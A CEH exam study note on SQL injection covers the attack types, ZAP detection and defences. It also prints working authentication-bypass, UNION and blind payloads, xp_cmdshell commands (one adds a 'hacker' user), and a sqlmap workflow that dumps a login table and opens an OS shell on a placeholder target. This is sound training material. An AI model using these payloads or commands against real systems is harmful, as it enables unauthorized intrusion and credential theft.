---
tags:
  - CEH-v13
  - SQL-injection
  - sqlmap
  - MSSQL
  - OWASP-ZAP
  - CWE-89
  - WASC-19
  - in-band-sqli
  - blind-sqli
  - out-of-band-sqli
  - authentication-bypass
  - database-enumeration
  - os-shell
  - web-application-attacks
aliases:
  - SQL Injection
  - Module 15
  - SQLmap
date: 2026-06-25
---

# SQL Injection — Module 15

## Overview

**SQL Injection (SQLi)** is a code injection technique exploiting insufficient input validation — user-supplied data is interpreted as SQL commands by the backend database engine.

**Attack surface:** Any web application that:
- Builds SQL queries by concatenating user input
- Fails to use parameterized queries / prepared statements
- Lacks proper input sanitization or escaping

---

## SQL Injection Attack Impact

| Attack Goal | What the Attacker Achieves |
|---|---|
| **Authentication Bypass** | Login without valid credentials; gain admin access |
| **Authorization Bypass** | Alter authorization data stored in DB to escalate privileges |
| **Information Disclosure** | Extract sensitive data — credentials, PII, financial records |
| **Compromised Data Integrity** | Deface pages, insert malicious content, modify DB records |
| **Compromised Availability** | Delete records, logs, audit trails; DoS the application |
| **Remote Code Execution** | Execute OS-level commands via database functions (xp_cmdshell on MSSQL) |

---

## SQL Injection Classification

### Three Main Types (CEH Core Taxonomy)

| Type | Description | Mechanism |
|---|---|---|
| **In-band SQLi** | Attack and data retrieval use the **same channel** (HTTP) | Error-based, UNION-based |
| **Blind / Inferential SQLi** | No direct output — attacker infers data from app behavior | Boolean-based, Time-based |
| **Out-of-band SQLi** | Data exfiltration via a **different channel** | DNS lookups, HTTP requests, file write/read, DB email functions |

### Subtypes Within Each Category

#### In-Band SQLi
- **Error-based:** Force database errors that reveal schema/data in error messages
- **UNION-based:** Append `UNION SELECT` to extract data from other tables

#### Blind SQLi
- **Boolean-based:** Send queries that yield True/False app responses; infer data bit by bit
  ```sql
  ' AND 1=1 --    → page loads normally (True)
  ' AND 1=2 --    → page breaks or returns different content (False)
  ```
- **Time-based:** Inject time-delay functions to confirm injection and exfil data
  ```sql
  ' AND SLEEP(5) --              (MySQL)
  ' WAITFOR DELAY '0:0:5' --     (MSSQL)
  ```

#### Out-of-Band SQLi
- Relies on DB server capabilities to make outbound network connections
- MSSQL: `xp_cmdshell` for OS commands, DNS exfiltration via `xp_dirtree`
- Less common but harder to detect (no response in HTTP channel)

> [!important] Exam Tip
> CEH always tests the three-type classification: **In-band** (same channel), **Blind/Inferential** (no direct output), **Out-of-band** (different channel). Know what distinguishes each.

---

## Manual SQL Injection — Key Payloads

### Authentication Bypass

```sql
-- Classic bypass (admin without password)
' OR '1'='1
' OR '1'='1' --
' OR '1'='1' /*
admin' --
admin'/*
' OR 1=1 --
" OR "1"="1
```

### Testing for Injection

```sql
-- Single quote to trigger error
'

-- Comment out rest of query
' --
' /*

-- Boolean test
' AND 1=1 --    (returns normal result)
' AND 1=2 --    (returns different/empty result = injectable)
```

### UNION-Based Extraction

```sql
-- Find number of columns
' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 3 --    (error here = 2 columns exist)

-- Extract data (MSSQL)
' UNION SELECT NULL, NULL --
' UNION SELECT table_name, NULL FROM information_schema.tables --
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users' --
```

### MSSQL-Specific

```sql
-- Enumerate databases
' UNION SELECT name, NULL FROM master..sysdatabases --

-- OS command execution (requires sysadmin)
'; EXEC xp_cmdshell('whoami') --
'; EXEC xp_cmdshell('net user hacker Pass123 /add') --
```

> [!warning] OPSEC
> `xp_cmdshell` is disabled by default in MSSQL 2005+. Exploitation requires sysadmin privileges and reconfiguration. sqlmap handles this automatically with `--os-shell`.

---

## sqlmap — Automated SQL Injection Tool

**sqlmap** is an open-source penetration testing tool that automates SQLi detection and exploitation. Supports all major databases: MySQL, MSSQL, Oracle, PostgreSQL, SQLite, DB2.

### Supported Injection Techniques (sqlmap)

| Technique | Code | Description |
|---|---|---|
| Boolean-based blind | B | True/False query inference |
| Time-based blind | T | Delay-based inference |
| Error-based | E | Extract data from DB error messages |
| UNION query-based | U | UNION SELECT data extraction |
| Stacked queries | S | Execute multiple statements with `;` |
| Out-of-band | O | DNS/HTTP channel exfiltration |

### Extracting the Session Cookie

Before running sqlmap against authenticated pages, capture the session cookie:

1. Log in to target site normally
2. Open browser **Developer Tools** (F12 or Right-click → Inspect)
3. Go to **Console** tab
4. Type:
   ```javascript
   document.cookie
   ```
5. Copy the returned cookie string — pass it to sqlmap via `--cookie`

### sqlmap Command Reference

#### Enumerate Databases

```bash
sqlmap -u "http://target.com/page.aspx?id=1" \
  --cookie="[session_cookie]" \
  --dbs
```

- `-u` — target URL (must include vulnerable parameter)
- `--cookie` — session cookie for authenticated pages
- `--dbs` — enumerate all accessible databases

#### Enumerate Tables in a Database

```bash
sqlmap -u "http://target.com/page.aspx?id=1" \
  --cookie="[session_cookie]" \
  -D [database_name] \
  --tables
```

- `-D` — specify target database name

#### Dump Table Contents

```bash
sqlmap -u "http://target.com/page.aspx?id=1" \
  --cookie="[session_cookie]" \
  -D [database_name] \
  -T [table_name] \
  --dump
```

- `-T` — specify target table name
- `--dump` — extract all rows from the table

#### Dump Specific Columns

```bash
sqlmap -u "http://target.com/page.aspx?id=1" \
  --cookie="[session_cookie]" \
  -D [database_name] \
  -T [table_name] \
  -C "username,password" \
  --dump
```

- `-C` — comma-separated column names to dump

#### Acquire OS Shell (MSSQL)

```bash
sqlmap -u "http://target.com/page.aspx?id=1" \
  --cookie="[session_cookie]" \
  --os-shell
```

- `--os-shell` — interactive OS shell via `xp_cmdshell` (MSSQL) or UDF injection (MySQL)
- Once shell is active: run `hostname`, `TASKLIST`, `whoami`, `ipconfig`, etc.

### Full sqlmap Flag Reference

| Flag | Purpose |
|---|---|
| `-u` | Target URL |
| `--cookie` | Session cookie |
| `--dbs` | Enumerate databases |
| `-D` | Select database |
| `--tables` | Enumerate tables |
| `-T` | Select table |
| `-C` | Select columns |
| `--dump` | Dump table data |
| `--dump-all` | Dump all databases |
| `--os-shell` | Interactive OS shell |
| `--os-cmd` | Execute single OS command |
| `--sql-shell` | Interactive SQL shell |
| `--batch` | Auto-answer all prompts (non-interactive mode) |
| `--level` | Test intensity 1–5 (default 1) |
| `--risk` | Risk level 1–3 (default 1); higher = more disruptive |
| `--dbms` | Force DBMS type (e.g., `mssql`, `mysql`) |
| `--technique` | Specific injection technique (B,T,E,U,S,O) |
| `-p` | Specific parameter to test |
| `--forms` | Parse and test HTML forms |
| `--tor` | Route through Tor network |
| `--random-agent` | Randomize User-Agent header |
| `-v` | Verbosity level 0–6 |

### sqlmap Interactive Prompts

During a scan, sqlmap asks confirmation questions. Standard answers:

| Prompt | Answer |
|---|---|
| Skip tests for other DBMSes? | **Y** |
| Include all tests for [DBMS]? | **Y** |
| Optimize DBMS delay responses? | **Y** |
| Retrieve command standard output? | **Y** |

> [!tip] Non-Interactive Mode
> Add `--batch` to auto-accept all defaults. Useful in scripted/automated workflows.

---

## Complete Attack Workflow: sqlmap against MSSQL

```bash
# Step 1: Get session cookie from browser console
# document.cookie → copy value

# Step 2: Enumerate all databases
sqlmap -u "http://www.target.com/viewprofile.aspx?id=1" \
  --cookie="ASPSESSIONID=...; other_cookie=..." \
  --dbs

# Step 3: Enumerate tables in target database
sqlmap -u "http://www.target.com/viewprofile.aspx?id=1" \
  --cookie="..." \
  -D targetdb \
  --tables

# Step 4: Dump credentials table
sqlmap -u "http://www.target.com/viewprofile.aspx?id=1" \
  --cookie="..." \
  -D targetdb \
  -T User_Login \
  --dump

# Step 5 (Optional): Get OS shell
sqlmap -u "http://www.target.com/viewprofile.aspx?id=1" \
  --cookie="..." \
  --os-shell
# Then: hostname, TASKLIST, whoami, ipconfig
```

**sqlmap output reveals:**
- Backend DBMS type and version
- Web server OS
- Web application technology stack
- All accessible database names
- Table structures
- Complete table data (including plaintext or hashed passwords)

---

## SQL Injection Detection with OWASP ZAP

**OWASP ZAP** automated scan detects SQLi by sending crafted payloads to every discovered parameter and analyzing the responses for error patterns and behavioral changes.

### ZAP Alert Risk Levels

| Flag Color | Risk Level | Example |
|---|---|---|
| 🔴 Red | **High** | SQL Injection, RCE |
| 🟠 Orange | **Medium** | Missing CSP, CSRF |
| 🟡 Yellow | **Low** | X-Frame-Options missing, cookie without secure flag |
| 🔵 Blue | **Informational** | Information disclosure |

### SQL Injection Alert Details

Each ZAP SQL Injection finding shows:
- **Risk:** High
- **Confidence:** Medium/High
- **Parameter:** the injectable parameter name
- **Attack:** the payload used to confirm injection
- **CWE ID:** standardized weakness identifier
- **WASC ID:** Web Application Security Consortium ID

### Key Identifiers for SQLi

| Standard | ID | Description |
|---|---|---|
| **CWE** | **CWE-89** | Improper Neutralization of Special Elements used in an SQL Command |
| **WASC** | **WASC-19** | SQL Injection |
| **OWASP Top 10** | **A03:2021** | Injection (includes SQLi) |

> [!important] Exam Tip
> **CWE-89** = SQL Injection. **WASC-19** = SQL Injection. Both are standard references CEH questions use. ZAP reports both in its alert details pane.

### Other SQL Injection Detection Tools

| Tool | Notes |
|---|---|
| **Burp Suite** | Manual and active scan; Intruder for payload fuzzing |
| **DSSS** (Damn Small SQLi Scanner) | Lightweight Python-based SQLi scanner |
| **Snort** | IDS/IPS — detect SQLi patterns in traffic signatures |
| **HCL AppScan** | Enterprise DAST — comprehensive web app scanner |
| **jSQL Injection** | GUI-based Java tool; multi-DB support |
| **Havij** | Automated SQLi tool (Windows-based) |
| **NoSQLMap** | Targets NoSQL databases (MongoDB, CouchDB) |
| **Mole** | CLI-based SQLi exploitation tool |

---

## Countermeasures and Defense

### Primary Defenses (OWASP Recommended Order)

1. **Prepared Statements (Parameterized Queries)** — most effective
   ```python
   # Python + psycopg2 (safe)
   cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))
   
   # NOT this (vulnerable)
   cursor.execute("SELECT * FROM users WHERE id = " + user_id)
   ```

2. **Stored Procedures** — pre-compiled SQL; user input passed as parameters only

3. **Whitelist Input Validation** — only permit expected characters/patterns; reject everything else

4. **Escaping User-Supplied Input** — escape special characters if parameterization is not possible

5. **Least Privilege** — DB account used by the application should have minimum required permissions (no `xp_cmdshell`, no DDL)

6. **Error Handling** — suppress database error messages from users; log internally

7. **WAF (Web Application Firewall)** — detect and block SQLi patterns in HTTP traffic

> [!important] CEH Exam Priority
> The **most effective** defense against SQL injection is **Prepared Statements (Parameterized Queries)**. Input validation and WAFs are secondary controls. This is a commonly tested distinction.

---

## Exam Cheatsheet

### SQL Injection Types

| Type | Subtype | Key Characteristic |
|---|---|---|
| **In-band** | Error-based | DB error messages reveal data |
| **In-band** | UNION-based | UNION SELECT appends attacker's query |
| **Blind** | Boolean-based | True/False response difference |
| **Blind** | Time-based | `SLEEP()` / `WAITFOR DELAY` confirms injection |
| **Out-of-band** | DNS/HTTP | Data exfil via separate network channel |

### sqlmap Essential Commands

| Command | Purpose |
|---|---|
| `sqlmap -u "URL" --cookie="..." --dbs` | Enumerate all databases |
| `sqlmap -u "URL" --cookie="..." -D db --tables` | Enumerate tables in database |
| `sqlmap -u "URL" --cookie="..." -D db -T tbl --dump` | Dump table contents |
| `sqlmap -u "URL" --cookie="..." --os-shell` | Interactive OS shell |
| `sqlmap -u "URL" --batch --dbs` | Non-interactive (auto-answer Yes) |

### sqlmap Flags

| Flag | Meaning |
|---|---|
| `-u` | Target URL |
| `--cookie` | Session cookie |
| `--dbs` | List databases |
| `-D` | Select database |
| `--tables` | List tables |
| `-T` | Select table |
| `--dump` | Dump table data |
| `--os-shell` | OS command shell (via xp_cmdshell on MSSQL) |
| `--batch` | Auto Yes to all prompts |
| `--level` | Depth of tests (1–5) |
| `--risk` | Destructiveness of tests (1–3) |
| `--dbms` | Force database type |

### Common SQL Injection Payloads

```sql
-- Auth bypass
' OR '1'='1' --
admin' --

-- Boolean test
' AND 1=1 --   (True → normal)
' AND 1=2 --   (False → different behavior = injectable)

-- Time-based (MSSQL)
'; WAITFOR DELAY '0:0:5' --

-- Time-based (MySQL)
' AND SLEEP(5) --

-- UNION test
' UNION SELECT NULL --
' UNION SELECT NULL, NULL --
```

### Standards and IDs

| Standard | ID | Applies To |
|---|---|---|
| CWE | **89** | SQL Injection |
| WASC | **19** | SQL Injection |
| OWASP Top 10 | **A03:2021** | Injection (includes SQLi) |

### ZAP Risk Flag Colors

| Color | Risk |
|---|---|
| 🔴 Red | High |
| 🟠 Orange | Medium |
| 🟡 Yellow | Low |
| 🔵 Blue | Informational |

### Key Distinctions for CEH MCQs

| Question | Answer |
|---|---|
| Most effective SQLi defense | Prepared statements / parameterized queries |
| Same channel attack/result = | In-band SQL injection |
| No direct output from DB = | Blind / Inferential SQL injection |
| Different channel exfil = | Out-of-band SQL injection |
| CWE for SQL injection | CWE-89 |
| WASC for SQL injection | WASC-19 |
| MSSQL OS command function | `xp_cmdshell` |
| sqlmap OS shell flag | `--os-shell` |
| sqlmap enumerate all DBs flag | `--dbs` |
| How to get session cookie (browser) | `document.cookie` in browser Console |
